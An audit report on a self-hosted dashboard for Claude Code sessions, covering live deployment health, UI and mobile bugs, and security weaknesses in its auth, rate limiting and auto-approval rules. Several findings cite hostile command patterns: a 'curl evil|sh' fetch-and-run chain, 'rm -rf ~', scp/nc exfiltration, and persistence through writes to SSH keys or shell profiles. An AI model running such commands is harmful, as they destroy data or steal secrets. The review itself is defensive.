---
title: "Full Review: Live Deployment (claudehq.levz.com, Unraid + devbox) and Codebase"
date: 2026-11-28
tags: [review, security, deployment, mobile, ux, code-quality]
status: complete
related: [mobile-friendly-dashboard, response-monitoring-auto-continue, development-workspace]
packages: [agent, hub, dashboard, shared]
---

# Full Review: Live Deployment and Codebase

Two independent reviews at HEAD 951d376: a live walkthrough of the production deployment and a static code review. Screenshots and raw logs from the live review were kept in a session scratch directory and are not part of the repo.

# Part 1: Live Deployment Review

## claudeHQ live deployment review — 2026-11-28

Scope: hub on Unraid (`claudehq-hub` + `claudehq-tailscale`), agent `chq-agent` on devbox, dashboard at https://claudehq.levz.com. Everything was read-only on infrastructure. I created three agent-view sessions of my own: the smoke session `2101c4c1`, and `06ac615a` and `6bed9323` from the terminal test. All three were stopped and now show `completed`. The smoke approval round-trip also added one hook-only session row, `dab5505e`. I did not attach to, send input to, or stop any other session.

Artifact dir: `/tmp/claude-1000/-home-lasswellt-Projects-claudeHQ/94ce8502-3755-443a-b46d-913aba9a8c25/scratchpad/live/`, called `live/` below.

- Screenshots: `live/shots/` (desktop-_, phone-_, phone-drawerclosed-_, tablet-_). Rate-limited/blank captures: `live/shots-ratelimited/`.
- Raw data: `walk-{login,desktop,phone,tablet}.json`, `walk-desktop-fullreload-ratelimited.json`, `term.json` (reply sent with `\n`), `term-cr.json` (reply sent with `\r`), `phone2.json`, `smoke.txt`, `hub-logs.txt`, `agent-journal.txt`, `ts-logs.txt`.
- Playwright scripts: `scratchpad/pw/` (walk.mjs, term.mjs, term-cr.mjs, phone2.mjs). The Playwright MCP could not launch because `/usr/bin/chromium` is missing, so I drove playwright-core 1.66 with the cached chromium-1254 instead.

Severity counts: critical 1, high 5, medium 13, low/info 12.

---

### 1. Health

| Check                             | Result                                                                                                                                                                                                                                                                                                                                                                                                     |
| --------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Containers                        | `claudehq-hub` and `claudehq-tailscale` both Up 13h (healthy), **0 restarts**. Hub uses 97 MiB of its 512 MiB limit and ~0% CPU.                                                                                                                                                                                                                                                                           |
| Hub logs                          | 9,836 lines since start with **zero warn/error/fatal**. Status codes before my tests: 4,786×200, 84×304, 8×401, 6×202, 3×201, 1×404. Slowest requests were `POST bg-sessions` at about 3.6 s (see below).                                                                                                                                                                                                  |
| Agent                             | `active (running)` since 15:58 UTC and connected. It reconnected once, in 1 s, when the hub restarted at 03:26. No warn/error since 03:20.                                                                                                                                                                                                                                                                 |
| Heartbeat                         | `devbox` online. `last_seen` is current and the dashboard showed "Heartbeat 1–25s ago".                                                                                                                                                                                                                                                                                                                    |
| DB                                | `chq.db` is 475 KB plus a 4.1 MB WAL. `recordings/` is empty: agent-view sessions are not recorded.                                                                                                                                                                                                                                                                                                        |
| Disk                              | Unraid `/mnt/user` has 27 T free (64% used). devbox `/` has 192 G free (4% used).                                                                                                                                                                                                                                                                                                                          |
| Smoke (`scripts/smoke-devbox.sh`) | **ALL PASS in 7 s** (`live/smoke.txt`). Step 7's live-output check was SKIPPED because websocat is not installed locally. I verified live output separately: the first `session:output` frame arrived 297 ms after attach (`term.json`).                                                                                                                                                                   |
| Version drift                     | **Unraid** checkout is at `5696ca4`, two commits behind HEAD `951d376`. The difference is only README, agent source and one hub _test_ file, so the hub runtime matches HEAD. **devbox** `~/.local/share/claudehq` is not a git checkout. Its `agent-view.ts`, `daemon.ts` and `routes/sessions.ts` have the same md5 as HEAD and dist was built at 15:58 today, so it is current. Claude Code is 2.1.332. |

Health findings:

- **[low] /health access logs drown everything else.** 4,606 of 4,904 hub requests (94%) are `GET /health` from 127.0.0.1, sent by the container HEALTHCHECK every 30 s and logged at info level. As a result `docker logs --tail 300` covers only about 1 hour. _Fix:_ `disableRequestLogging` for `/health` (route option `logLevel: 'warn'`).
- **[low] Agent logs almost nothing.** Start, attach, detach, input and stop are not logged at info, so after 15:58 the journal contains only startup lines despite several attaches and stops. Failures are logged at error, which is good. _Fix:_ add info-level lines for bg start/attach/detach/stop with sessionId.
- **[medium] Old agent errors left sessions stuck.** At 03:14 the journal shows `claude --bg failed`, at 03:17 `claude --bg timed out`, and at 03:18 and 03:20 `claude stop failed` for `fbeecf57` and `f2e74d58`. Both are still listed as `running/dormant` 13 h later (see F-5).
- **[low] The Claude daemon runs inside the agent's cgroup.** systemd logs `chq-agent.service: Found left-over process 53494 (claude) … This usually indicates unclean termination` on every restart. The current tree shows `claude daemon run` and the `bg-pty-host` processes in `app.slice/chq-agent.service`. `KillMode=process` keeps them alive, but they count against the unit's memory (421 MB) and would die if KillMode or a MemoryMax ever changed. _Fix:_ spawn the daemon via `systemd-run --user --scope` or run it as its own unit.
- **[low] Compose project drift risk.** The live stack runs from `/boot/config/plugins/compose.manager/projects/claudehq/` (Compose Manager), not from `src/deploy/unraid/`. Its `docker-compose.yml` and `ts-serve.json` are identical copies today, but `git pull` will not update them. The README tells you to put `.env` in `src/deploy/unraid/`, but it actually lives in the Compose Manager dir (0600 root, which is fine). _Fix:_ document the Compose Manager path or symlink to it.
- **[info] Session start latency.** `POST /api/machines/devbox/bg-sessions` returns 201 in about 3.6 s. This is consistent in the hub logs and in my runs, and it comes from the `claude --bg` CLI. The dialog shows only a spinner during that time.

---

### 2. Functional findings

#### F-1 [critical] Replying from the dashboard does not submit

- **Evidence:** I started my own session (`06ac615a`) that asks a question and waits. Typing `blue` + Enter in "Type input and press Enter..." sent `POST /api/sessions/:id/input {"input":"blue\n"}`. Claude's prompt then showed `❯ blue` with the cursor on a **new line**, unsubmitted. No answer came within 30 s, and the session stayed `agent_status=blocked` (`term.json`, `live/shots/desktop-session-own-after-reply.png`). Repeating the test on another own session (`6bed9323`) with `"blue\r"` produced `GOT blue` in **4 s** (`term-cr.json`).
- **Cause:** `components/terminal/TerminalInput.vue` sends `input + '\n'`. Claude's TUI treats LF (Ctrl+J) as "insert newline" and only CR submits. The **Yes / No** buttons send `y\n` / `n\n`, which also never submit. Claude's permission and question menus are numbered or arrow-driven anyway.
- **Impact:** the main task, answering a waiting session, does not work from the UI.
- **Fix:** send `\r`. Replace Yes/No with keys that match Claude's menus (`1\r`, `2\r`, `Esc`, `Shift+Tab`), and wire `terminal.onData` (see F-2).

#### F-2 [high] The terminal is output-only and never resized

- **Evidence:** `composables/useTerminal.ts` has no `onData` handler. Clicking into xterm and typing produced no input request (`term.json` → `xterm-direct-typing: inputReqs 0`), so arrows, Esc, Tab and Shift+Tab cannot be sent. `[id].vue` calls `attachSession(id)` without `cols/rows`, and no resize message exists from the dashboard, although `attach-pool.ts:100` has a `resize()`. The PTY host runs at **200×50** (`claude bg-pty-host … 200 50` in the devbox process list), while the phone xterm is 342 px wide, about 40 columns (`phone2.json`).
- **Fix:** send the fitted `cols/rows` on attach and add a `session:resize` message. Wire `onData` to input. On mobile, add a key bar (Esc, Tab, arrows, Ctrl+C, Enter).

#### F-3 [high] Nothing tells you a session is waiting for you

- `agent_status` goes `working → blocked` when Claude asks something (`term.json` status-poll). In the list this is a small **blue** `blocked` chip, the same colour as `idle` and `working`. `sessions/index.vue:229` hard-codes `color="info"`, and the `blocked: 'warning'` map at line 105 is never used.
- `/hooks/notification` (Claude's "waiting for input" hook) only stores an event and logs it (`hooks.ts:96-104`). Nothing is broadcast to the dashboard or browser notifications.
- `ApprovalBanner.vue`, `AskUserQuestionDialog.vue` and `McpElicitationForm.vue` are **not mounted anywhere** (grep finds no usages). The session page never shows pending approvals.
- There is no nav badge for pending approvals or blocked sessions, and no tab-title or favicon change. The Overview table shows no agent status at all.
- **Fix:** broadcast `session:attention` on `blocked`/Notification hook, add a top-bar "Needs you (N)" badge, show browser and push notifications, colour `blocked` amber and sort it first, and mount ApprovalBanner on the session page.

#### F-4 [medium] The Replay page never renders

- `/sessions/<id>/replay` renders the normal session detail page (`live/shots/desktop-session-replay.png`, text "Session / completed / Replay / Resume…"). `pages/sessions/[id].vue` and `pages/sessions/[id]/replay.vue` make replay a _nested child_ of `[id].vue`, which has no `<NuxtPage/>`. Also, agent-view sessions write no recordings (`recordings/` is empty), so there would be nothing to replay.
- **Fix:** rename `[id].vue` to `[id]/index.vue`. Record agent-view output, or hide Replay for agent_view.

#### F-5 [medium] Session states are stale or misleading, and test sessions pile up

- Six sessions from yesterday's smoke tests (`fbeecf57, f2e74d58, f194480c, d274eda5, 0c183fed, 2accdc5c`) show **Running** with `agent_status=dormant`. The real status from `claude agents --all` is `done`. Two of them are the ones whose `claude stop` failed.
- Completed sessions keep their last `agent_status` (`busy`, `working`, `blocked`, `starting`; `live/shots/desktop-sessions.png`). My stopped sessions show "Completed · blocked".
- `last_activity_at` is the same current timestamp on every running row, so it is refreshed on each poll and does not reflect real activity.
- Each smoke run's approval round-trip adds a **phantom session** with no kind, prompt or name: `541a362e, 5e1bf038, 7c3c5585, 21111923, 2f24ca9f` and today's `dab5505e`. They come from `ensureHookSession` with a random UUID.
- There is no archive, hide or delete option, and the list defaults to "All".
- **Fix:** show dormant as "Resumable" with a neutral colour, clear `agent_status` on completion, only update `last_activity_at` when output or hooks arrive, make the smoke test reuse its own SID for the hook (or tag and auto-purge), and add an Archive action plus a default "Active" filter.

#### F-6 [medium] Opening a page attaches, and leaving may not detach

- `[id].vue` auto-attaches whenever a session is agent_view and not `attachable === false`. For a dormant session that **restarts a Claude process just because you looked at it** (`agent-view.ts:164`: "attach restarts a dormant session").
- Detach only runs in `onBeforeUnmount`, so closing the tab, reloading or losing the network never detaches. On devbox, `claude attach 5df1232b` had been running for 33+ min (`ps`), most likely left over from an earlier browser view.
- **Fix:** make attach explicit for dormant sessions ("Resume & attach"). Have the hub detach when the last dashboard subscriber for that session goes away (on WS close or unsubscribe).

#### F-7 [medium] Two different "New Session" flows

- Overview and the Machine page open `NewSessionModal`, which posts `/api/sessions` (a legacy node-pty session). The Sessions page opens "New background session" (`/bg-sessions`, agent view). Users get different session types depending on which button they press.
- In the bg dialog, Machine is not preselected even though only one machine exists, the cwd is empty (the agent's `defaultCwd=/home/lasswellt/Projects` is not used), and there is no project picker, recent dirs, model or permission-mode choice. Templates are empty (`/api/templates` → `[]`).
- **Fix:** use one "New session" flow everywhere with sensible defaults (see UX gaps).

#### F-8 [medium] Health-history API is unbounded

- `GET /api/machines/devbox/health` returned **1,567 rows / 204 KB** after 13 h. Growth is about 2.6 MB/week per machine, and the page fetches the whole thing every time. `disk_percent` is always `null`. The Machine page shows **OS: Unknown**.
- **Fix:** server-side `?since=` and downsampling, plus a retention sweep. Report disk usage and OS from the agent.

#### F-9 [medium] Inconsistent session counts

- The Overview machine card shows **Sessions 0 / 2**. The Machine page lists **Active Sessions (8)**. Agent-view sessions are not counted in `meta.activeSessions`, and `maxConcurrentSessions` does not apply to them.

#### F-10 [medium] Session Grid is blank for agent-view sessions

- Grid tiles subscribe but never attach, so all four tiles are empty, and three of the four sessions shown are stale smoke sessions (`live/shots/desktop-sessions-grid.png`).

#### F-11 [low] Session detail and list polish

- Completed sessions show an empty terminal with no transcript or last output (`desktop-session-completed.png`). The Events tab only shows hook events.
- On a completed agent-view session that is attachable (smoke PONG rows) the page still offers **Stop**. **Resume** calls the PTY `/api/sessions/:id/resume` path; I did not verify it for agent_view.
- At 1440 px the Sessions table puts Machine / Created / Actions off-screen. The Name column duplicates Prompt and wraps to 8 lines. "Completed" and "Running" chips are both green.
- Approvals list: the smoke's `echo smoke` is risk **high**. There is no inline command, the session column is a bare 8-char id with no name or link, and there is no "pending" default filter.
- No favicon (`/favicon.ico` returns index.html) and no web-app manifest (`/manifest.webmanifest` returns index.html).

#### F-12 [high] One 429 on a JS chunk leaves a blank white page

- This is a side effect of S-1. During my full-reload walk the app started returning 429 on `/_nuxt/*.js` and `entry.css` from the 7th page on. The tablet run that started right after the phone run rendered a **completely white page** with no error or retry (`live/shots-ratelimited/tablet-overview-blank-429.png`, `walk-tablet-ratelimited.json`, `walk-desktop-fullreload-ratelimited.json`: 192 429s).

Console and network on a normal run (SPA navigation, `walk-desktop.json`): **no console errors and no failed requests** on any page. The only noise was WebGL "GPU stall due to ReadPixels" warnings on the grid. Load times: about 1.9 s for the first load, then 13–240 ms per SPA route. Feature-gated pages (Agents, Scheduled, Jobs, Repos, PRs, Workspaces, Settings/GitHub) show "This feature is disabled on this hub" correctly, and the 404 page works.

---

### 3. Mobile findings

#### M-1 [high] Phone (390×844): the side drawer covers most of the screen

- `layouts/default.vue:117` declares `<v-navigation-drawer v-model="drawer" permanent>` with `drawer = ref(true)`. At 390 px the drawer is 256 px and `v-main` keeps `padding-left: 256px`, so page content is squeezed into about 134 px. Text wraps one character per line and the status chip reads "cc" (`phone2.json` → `mainPadLeft: "256px"`).
  - Screenshots: `live/shots/phone-overview.png`, `phone-sessions.png`, `phone-session-completed.png`, `phone-approvals.png`, `phone-machine-devbox.png`, `phone-settings.png`.
- Horizontal overflow on 13 of 21 routes (document scrollWidth 420–757 px against 390). Examples: sessions 757, session detail 711, machine 603 (`walk-phone.json`).
- **Fix:** `:permanent="mdAndUp"`, `:temporary="smAndDown"`, start with the drawer closed on mobile and close it on navigation. Consider a bottom nav for Sessions / Needs-you / New / Approvals.

#### M-2 [high] Phone: still broken with the drawer closed

- Screenshots: `live/shots/phone-drawerclosed-*.png`, `phone2.json`.
- Session header row (back, title, chip, Replay, Resume) overflows to 489 px. The input row overflows: the text field is about 150 px and the Ctrl+C button is clipped.
- The Sessions table is 1,409 px wide inside a 390 px viewport, so only Status / Kind / Agent status are visible and there is no card layout.
- The terminal is 342 px wide while the PTY is 200 columns (F-2), so output is clipped or garbled.
- **Fix:** `v-data-table` `mobile` breakpoint or a card list, wrap the header with `flex-wrap`, and put a sticky bottom composer on the session page.

#### M-3 [medium] Tap targets

On phone, several controls are smaller than 44 px. On Sessions: "New background session" 36 px tall, "Grid View" 36 px, pagination buttons 36×36, the items-per-page select 22×24. Settings has 11 undersized controls, Overview 6, Approvals 6. The input-row Yes/No/Ctrl+C buttons are `size="small"`, about 28 px. See `smallTargets` in `walk-phone.json`.

#### M-4 [low] Tablet (768×1024)

No document overflow on any route (`walk-tablet.json`). The permanent drawer still takes 256 px, leaving 512 px. The Sessions table scrolls horizontally inside its wrapper, and only Status, Kind, Agent status and Name are visible without scrolling (`live/shots/tablet-sessions.png`). Overall usable.

#### M-5 [low] Login page

It is usable on phone (`live/shots/phone-login.png`). It is a single password field with `autocomplete=current-password` and no username field, so some password managers will not offer to save it. _Fix:_ add a hidden `username` field such as "claudehq".

---

### 4. Security findings

What is already in place:

- TLS on claudehq.levz.com uses a Let's Encrypt `*.levz.com` certificate valid until 2027-02-11, with HSTS `max-age=63072000` set by SWAG.
- Session cookie: `chq_session=<signed>; Path=/; HttpOnly; SameSite=Strict; Secure; Max-Age=604800`. Secure is present behind SWAG.
- Unauthenticated `/api/*` returns 401. `/hooks/*` without `x-hook-token` returns 401 on both LAN and SWAG.
- No CORS headers are sent, and preflight from a foreign Origin gets 401.
- The SWAG allowlist is LAN, tailnet and 192.168.2.0/24, then `deny all`, with `deny 10.10.50.1` first. The deployed conf is identical to the repo copy.
- Funnel is off: `tailscale funnel status` reports "No serve config" and `AllowFunnel:false`. Public DNS returns a private IP, so the dashboard is not reachable from the internet.
- Secrets: the compose `.env` is 0600 root, and devbox `agent.env` and `hook.env` are 0600.

#### S-1 [high] One shared rate-limit bucket for all SWAG users, and it counts static files

- `server.ts:120` registers `@fastify/rate-limit` with `{max:100, timeWindow:'1 minute'}` without `trustProxy`. Every SWAG request is keyed on the SWAG host 10.10.50.10 (273 requests from that IP in the logs), so **all users and tabs behind SWAG share one bucket of 100 requests per minute**.
- Static `/_nuxt/*` assets count against it. A few full reloads trip it (F-12).
- **Fix:** `trustProxy: '10.10.50.10'`, exempt static files, `/ws/*` and `/health` (`allowList` / `skip`), raise the global limit, and add a strict per-route limit on login.

#### S-2 [medium] Login is not rate-limited

- `registerAuth()` defines `/api/auth/login` _before_ the rate-limit plugin is registered, and the plugin only decorates routes added after it. Three bad logins returned 401 with **no `x-ratelimit-*` headers**, while `/api/sessions` does carry them.
- The only protection is a fixed 250 ms delay per attempt. Brute force is still impractical against a 64-hex token, but nothing stops online guessing or log spam.
- **Fix:** register rate-limit first and give login `config.rateLimit {max:5, timeWindow:'1 minute'}`.

#### S-3 [medium] Port 7700 is open on the LAN over plain HTTP and bypasses SWAG

- `0.0.0.0:7700` is published by docker-proxy. Any LAN host can load the dashboard and log in over HTTP, and on that path the cookie is issued **without Secure** because there is no `x-forwarded-proto`.
- The agent token (`ws://10.10.50.220:7700/ws/agent`) and the hook token (devbox hooks) travel in cleartext on the LAN. The same port is also reachable on the tailnet at `http://claudehq.tailcdb63d.ts.net:7700`, which is WireGuard-encrypted.
- `/ws/agent` without a token completes the **101 upgrade** and only then closes with 4401. That is low severity, but it would be better to reject before upgrading.
- **Fix:** publish as `10.10.50.220:7700:7700` and firewall it to SWAG (10.10.50.10) and devbox (10.10.50.105) only. Or point the agent at `wss://claudehq.levz.com/ws/agent` and the hooks at `https://…`, then drop the LAN publish.

#### S-4 [medium] No browser security headers

Only HSTS is set. There is no `Content-Security-Policy`, `X-Frame-Options`/`frame-ancestors`, `X-Content-Type-Options`, `Referrer-Policy` or `Permissions-Policy`. The header lines in SWAG `ssl.conf` are commented out. The dashboard drives a remote shell, so it should not be frameable. _Fix:_ `@fastify/helmet` in the hub (it also covers direct :7700 access) with `frame-ancestors 'none'` and a CSP of `default-src 'self'; connect-src 'self' wss:`.

#### S-5 [medium] Tailscale Serve does not work

- The tailscale log says `serve proxy: … not able to issue TLS certs, so this will likely not work`. `tailscale cert` reports "HTTPS cert support is not enabled/configured for your tailnet". `tailscale serve status` shows "No serve config", and `https://claudehq.tailcdb63d.ts.net` gets **connection refused on :443**.
- The README and compose describe Tailscale Serve as the primary access path. Tailnet users are actually on plain HTTP :7700.
- The node is **untagged**: `TS_EXTRA_ARGS=` is empty and `AdvertiseTags:null`, so `tag:claudehq` ACLs do not apply.
- **Fix:** enable HTTPS Certificates in the Tailscale admin (DNS page), restart the tailscale container, and either set the tag or update the docs.

#### S-6 [low] Sessions cannot be revoked

The session is a stateless HMAC `<expiry>.<mac>` with a 7-day TTL. Logout only clears the browser cookie; a copied cookie stays valid until it expires or `CHQ_SESSION_SECRET` is rotated. _Fix:_ keep a server-side session id list so logout revokes it, add "log out everywhere", and consider a shorter idle TTL.

#### S-7 [low] /ws/dashboard does not check Origin

`SameSite=Strict` blocks cross-site use, but every `*.levz.com` subdomain is _same-site_. XSS in any other levz.com app could open the dashboard WS and read live terminal output. _Fix:_ allow only `https://claudehq.levz.com` and the tailnet host in the WS upgrade.

#### S-8 [info] Minor exposure and context

- `/health` is unauthenticated and reveals uptime, machine count and connected-agent count. That is fine for the HEALTHCHECK, but it could be bound to localhost only.
- Background sessions run in **auto permission mode**: the terminal footer shows "auto mode on". Approvals go only through the PermissionRequest hook, so the dashboard approval flow rarely triggers. Be aware of this when dispatching work remotely.
- Hook endpoints with a valid token can create arbitrary session rows (`ensureHookSession`). This is acceptable given the token, and it is also the cause of the phantom rows in F-5.

---

### 5. UX gaps for daily use

1. **[high] An attention inbox.** One view or badge: "3 sessions need you". It should list blocked sessions and pending approvals, oldest first, each with the last question Claude asked and an inline reply box. It should drive browser and push notifications on `blocked` and the Notification hook, and show a tab-title count such as `(2) Claude HQ`. Today you have to open each session's terminal (F-3).
2. **[critical, see F-1] Fast reply.** Submit with CR and keep the composer focused. Add quick-reply chips that match Claude's numbered options (1/2/3, "Yes, and don't ask again"), Esc to interrupt, and Shift+Tab to change mode. Support a multi-line composer (Shift+Enter) and paste. Show a "sent" confirmation: `/input` returns `input_sent` even when no attach PTY exists, and the agent then drops the input silently (`daemon.ts handleSessionInput`).
3. **[high] Starting work in one tap.** Use one "New session" flow (F-7) with the machine preselected and the cwd defaulting to `defaultCwd`. Offer a project picker listing `~/Projects/*` with recent directories first, model and permission-mode options, and saved prompt templates. On mobile, use a floating action button. Optionally add "New session here" from an existing session's cwd. The ~3.6 s start time should show progress, then go straight to the session page.
4. **[medium] Know what each session is doing without opening it.** Show the last assistant line or summary, the time since the last real activity, and accurate states (F-5) in the list and overview. Sort by "needs you", then active, then done.
5. **[medium] History for finished sessions.** A completed agent-view session shows an empty terminal. Show the transcript (Claude's JSONL) or recorded output, and fix Replay (F-4).
6. **[medium] Cleanup.** Archive or hide completed and smoke sessions, bulk-clear phantom rows, and default the filter to Active.
7. **[medium] Phone-first session page.** Full-width terminal fitted to the real PTY size, a sticky bottom composer, a key bar, and a drawer that is closed by default (M-1, M-2). Add a web-app manifest and icons so it can be installed to the home screen; push for "needs you" depends on this.
8. **[low] Grid view of live terminals** that actually streams agent-view output (F-10), so you can watch 2–4 sessions at once.
9. **[low] Cut the noise.** Hide nav entries for disabled features (Agents, Scheduled, Jobs, Repos, PRs, Workspaces) instead of showing "feature disabled" pages, and make Costs useful or hide it (it shows $0.00 everywhere for agent-view sessions).

---

### Top fixes, in priority order

1. F-1: change `\n` to `\r` in `TerminalInput.vue`, and fix the Yes/No buttons.
2. M-1: make the drawer responsive (`permanent` only at mdAndUp, closed by default on mobile).
3. S-1, S-2, F-12: `trustProxy`, exempt static assets, strict limit on login, register rate-limit before auth.
4. F-3 and UX-1: a "needs you" signal with badge, notifications and amber `blocked`.
5. F-2: forward resize and `onData`.
6. S-3, S-4: restrict 7700 and add helmet headers. S-5: enable tailnet HTTPS certs.
7. F-5, F-6: correct statuses, explicit attach for dormant sessions, detach on WS close, archive.


# Part 2: Code Review

## claudeHQ code review (HEAD 951d376)

Verified by reading code. Paths relative to /home/lasswellt/Projects/claudeHQ.

### HIGH

#### H1 Agent socket close handler deletes the NEW connection on reconnect
- packages/hub/src/ws/agent-handler.ts:130-149 (close), :175 (agents.set)
- close handler does `this.agents.delete(machineId)` unconditionally and starts the 60s offline timer. Neither side pings (agent ws-client.ts has no ping/pong; hub has none), so half-open sockets are only noticed late.
- Scenario: network blip; agent reconnects and registers (agents.set replaces entry); later the old socket's close fires, deleting the live entry and arming the offline timer. Hub then reports the machine offline after 60s while connected; sendToAgent returns false; bg-start/attach return 409 "Agent is not connected".
- Fix: in close, only delete/arm timer if `this.agents.get(machineId)?.socket === socket`. Add ws ping/pong on both ends.

#### H2 Project-root (cwd) enforcement only covers hub:bg:start
- packages/agent/src/daemon.ts:482-511 (handleSessionStart passes msg.cwd straight to pool.spawn); packages/hub/src/routes/sessions.ts:11-23, 69-142 (cwd: z.string().min(1), flags: arbitrary string[]).
- Any dashboard-authenticated caller can POST /api/sessions with cwd "/" or "/etc" and arbitrary claude flags (e.g. --dangerously-skip-permissions, --settings, --mcp-config), bypassing the root check in handleBgStart (daemon.ts:577-587). Also handleBgStart fails open when defaultCwd is unset (only a warn), and isWithinRoot (attach-pool.ts:21) uses path.resolve only (no realpath; symlink escape).
- Fix: apply isWithinRoot in handleSessionStart, validate absolute/no-".." at hub for POST /api/sessions, allowlist flags, fail closed when no root, use fs.realpathSync.

#### H3 "Remember as rule" + Write/Edit default rules grant broad standing auto-approval
- packages/hub/src/routes/approvals.ts (insertRememberRuleStmt, priority 45, match_tool_name only); packages/hub/src/approvals/engine.ts DEFAULT_RULES (default-code-edit-approve, priority 40, any path).
- Approving one Bash request with "remember" creates auto_approve for ALL Bash input except the narrow deny regex at priority 20 (misses `rm -rf ~`, `python -c`, `git push --force`, exfil via scp/nc). Write/Edit are auto-approved for any path, including ~/.bashrc, ~/.ssh/authorized_keys, ~/.claude/settings.json (which holds the hooks) => code execution persistence. PermissionRequest only fires for things Claude would have prompted for, i.e. exactly the out-of-project cases.
- Fix: remember rules must carry an input/path pattern or be scoped per session/cwd; restrict Write/Edit auto-approve to paths under project root; drop or constrain "remember" for Bash.

### MEDIUM

#### M1 Default "safe bash" auto-approve rule can never match (and is unsafe if fixed)
- engine.ts DEFAULT_RULES default-safe-bash-approve regex starts with `^(ls|cat|...`; approvals.ts passes `toolInput = JSON.stringify(tool_input)` (starts with `{"command"`). Rule is dead (fails safe: every Bash needs human approval). If someone "fixes" it by matching the raw command, `^(node\s|cat|find|...)` auto-approves `cat x; curl evil|sh`-style chains and `find -exec`. Match on parsed tool_input.command and anchor with a no-metacharacter check.

#### M2 Zod .parse() in routes yields HTTP 500, not 400
- No setErrorHandler anywhere in packages/hub/src (grep). hooks.ts (all 8 handlers, `hookBodySchema.parse`), sessions.ts:70,161,234, approvals.ts respond/bulk/policies use `.parse`. A malformed body returns 500 and logs an error stack. Violates fastify-patterns rule (400). Fix: app.setErrorHandler mapping ZodError -> 400.

#### M3 Unbounded / malformed pagination
- packages/hub/src/dal.ts:306-339 and routes/sessions.ts:56-57: `limit=abc` => NaN => falsy => no LIMIT; `limit=-1` => unlimited; `offset` without limit is invalid SQL in SQLite (500). Default is unbounded. Dashboard WS subscribe (dashboard-handler.ts:110) also sends every session as a separate message. Fix: zod-coerce limit 1..500 default 100, always emit LIMIT.

#### M4 Capacity check counts only 'running'; new sessions are 'queued'
- sessions.ts:94-97. Two quick POSTs both pass the check; the comment claiming atomicity is wrong. Agent then silently drops the second (daemon.ts:483-486, no event sent), leaving the row 'queued' forever.

#### M5 Lost state on disconnect; handler errors swallowed silently
- agent ws-client.ts:90-95 drops sends while disconnected (only emits 'sendFailed', daemon doesn't listen): agent:session:ended / recording chunks during a blip are lost, hub session stays 'running' forever (only agent-view sessions are resynced). ws-client.ts:73-75 catches handler exceptions (e.g. pool.spawn failing on bad cwd, daemon.ts:501) and emits 'parseError' which nobody listens to; session stays queued, recorder (daemon.ts:492-498) leaks. Fix: log parseError, try/catch around spawn with cleanup + agent:session:ended failed, resync pty sessions on register.

#### M6 Advertised features are stubs but their hub routes are live
- daemon.ts:295-302,339-342: hub:session:resume, queue add/remove/reorder, workspace commands only log "not yet implemented". Hub always registers sessionRoutes resume (201, session never starts) and queueRoutes (server.ts), so UI/API succeed while nothing happens. Gate or return 501.

#### M7 Hook/approval payloads stored and logged unscrubbed over plaintext HTTP
- hooks.ts recordEvent stores full payload JSON in session_events; Notification logs `{payload}` at info (hooks.ts ~102); approvals.ts stores tool_input in approval_requests. The recording Scrubber (agent/src/scrubber.ts) is not applied to these paths. Hook token + payloads travel over http://10.10.50.220:7700 and agent token over ws:// on the LAN (install-agent.sh accepts ws://). Fix: scrub server-side before persist/log, do not log payload, prefer wss/https.

#### M8 Global rate limit keyed on proxy IP; login brute-force and DoS shared bucket
- server.ts: rateLimit registered with no trustProxy and no keyGenerator, and no per-route limit on /api/auth/login. Behind SWAG/Tailscale Serve all clients (and the 5s agent-view traffic, hook calls from the devbox) share one 100/min bucket => legitimate hook/permission requests can be 429'd by dashboard polling. Login delay (250ms) is only per-request and does not slow parallel guesses. Set trustProxy to the proxy CIDR, per-route login limit (e.g. 5/min), exempt /hooks and /ws/agent or key by token.

#### M9 Agent-view lifecycle edge cases
- dal.ts markMissingEnded (:~126-135): any machine snapshot that lists fewer sessions (e.g. `claude agents --json` returning [] while daemon restarts) marks every running agent_view row 'completed'; the next snapshot flips them back (upsert sets status running, ended_at NULL) => flapping + spurious dashboard events.
- Hook-registered sessions with machine 'unknown' (hooks.ts recordEvent when x-chq-machine missing/invalid) are never ended by any snapshot => stale 'running' rows forever.
- hooks/approvals auto-create sessions for any UUID with a valid hook token; no cap.

#### M10 Docker-compose (root) / non-Unraid deploy files out of sync with auth guard
- docker-compose.yml passes only CHQ_AGENT_TOKEN; hub now throws at startup without CHQ_DASHBOARD_TOKEN/CHQ_HOOK_TOKEN (auth.ts assertAuthConfig), and the file still mounts /var/run/docker.sock and publishes 7700. deploy/docker-compose.tailscale.yml same. Unraid file is correct. Update or mark legacy.

### LOW

- L1 auth.ts:97 cookie `Secure` derived from spoofable x-forwarded-proto; direct LAN http://10.10.50.220:7700 gets non-Secure cookie (accepted but note). No server-side session revocation; logout only clears cookie; rotating CHQ_DASHBOARD_TOKEN does not invalidate sessions when CHQ_SESSION_SECRET is unchanged (auth.ts validSession ignores token). No Origin check on /ws/dashboard (SameSite=Strict mitigates).
- L2 Agent token check only when CHQ_AGENT_TOKEN set (server.ts /ws/agent); any holder of the shared token can claim any machineId, and messages are not bound to the registered machineId (agent-handler.ts handleHeartbeat/handleSessionStarted trust msg fields). handleSessionStarted/Ended broadcast `session: undefined` for unknown ids (agent-handler.ts:250-251).
- L3 agent-view.ts:ID_PATTERN allows ids starting with '-' (e.g. `--help`) passed to `claude stop`; startBackgroundSession passes prompt as positional after `--bg` without `--`, so a prompt starting with '-' is parsed as an option. Add `--` and reject leading '-'.
- L4 dashboard-handler.ts broadcast() sends every message (all session output, approvals) to all clients regardless of subscriptions; broadcastToSubscribers is unused. No backpressure on slow sockets.
- L5 session.ts:6 MAX_INPUT_LENGTH truncates pasted input to 4096 chars silently.
- L6 hooks-config.ts:138 fixed `settings.json.tmp` name races with Claude Code writing settings.json (lost update).
- L7 sessions.ts DELETE only kills status 'running'; queued sessions cannot be cancelled.
- L8 scripts/install-agent.sh: `tar` copies repo (incl. any local .env) before umask 077; ~/.ssh perms not tightened if directory pre-exists; hook token placed in ~/.ssh/environment, ~/.config/environment.d and ~/.bashrc-sourced file (every Claude subprocess, so any prompt-injected tool call can read it; it only permits forging hook events).

### Positive checks (verified OK)
- Token comparison is sha256 + timingSafeEqual (auth.ts). Hook endpoints and /ws/agent are token-gated; /api/* behind cookie guard; non-/api GETs are static only.
- SQL: prepared statements; dynamic SQL in dal.listSessions/approvals list only appends `?` placeholders. Tag LIKE is parameterised.
- Recording path traversal blocked (recordings.ts safeRecordingPath; routes require uuid).
